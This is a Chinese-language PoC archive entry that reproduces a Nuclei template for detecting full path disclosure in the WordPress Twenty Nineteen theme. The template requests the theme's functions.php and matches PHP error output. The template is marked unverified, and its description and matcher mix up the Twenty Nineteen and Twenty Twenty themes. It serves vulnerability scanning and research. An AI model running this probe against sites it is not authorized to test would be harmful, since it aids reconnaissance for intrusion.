---
title: 'wordpress-twentynineteen-fpd: WordPress Twenty Nineteen - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Twenty Nineteen
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-twentynineteen-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Z7VEDQMhCDcKlYWSsfr-3QVucbqbEaSOMUmdKIGkYonyGAl6MtRsDRXAdSteDgKQ3FbDycA9D8cj7KLuusG4bJKKDn-c1HHn2BUVrld4nMxPtrzZbIcYGdio
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-twenty-nineteen-full-path-disclosure_28495
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20755478348
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20756173852
- https://wordpress.org/themes/twentynineteen/
---

# wordpress-twentynineteen-fpd: WordPress Twenty Nineteen - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z7VEDQMhCDcKlYWSsfr-3QVucbqbEaSOMUmdKIGkYonyGAl6MtRsDRXAdSteDgKQ3FbDycA9D8cj7KLuusG4bJKKDn-c1HHn2BUVrld4nMxPtrzZbIcYGdio) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Twenty Nineteen
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WordPress Twentytwenty themes was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated access to the full application path.

## PoC

```yaml
id: wordpress-twentynineteen-fpd

info:
  name: WordPress Twenty Nineteen - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The WordPress Twentytwenty themes was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated access to the full application path.
  reference:
    - https://wordpress.org/themes/twentynineteen/
  metadata:
    verified: false
  tags: wordpress,wp,wp-theme,twentytwenty,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/twentynineteen/functions.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'contains(body, "twentytwenty")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 4b0a00483046022100cd0decd2528c481e11875d0358012eee4baa2e191b1ec2143621adf97c129318022100c9f15b8cb7b656a1544bbb43b1ac924ccae0c3a6bc82cb54b817da7668d0237d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-twentynineteen-fpd-wordpress-twenty-nineteen-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-twentynineteen-fpd-wordpress-twenty-nineteen-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-twentynineteen-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-twenty-nineteen-full-path-disclosure_28495
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20755478348
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20756173852
- https://wordpress.org/themes/twentynineteen/
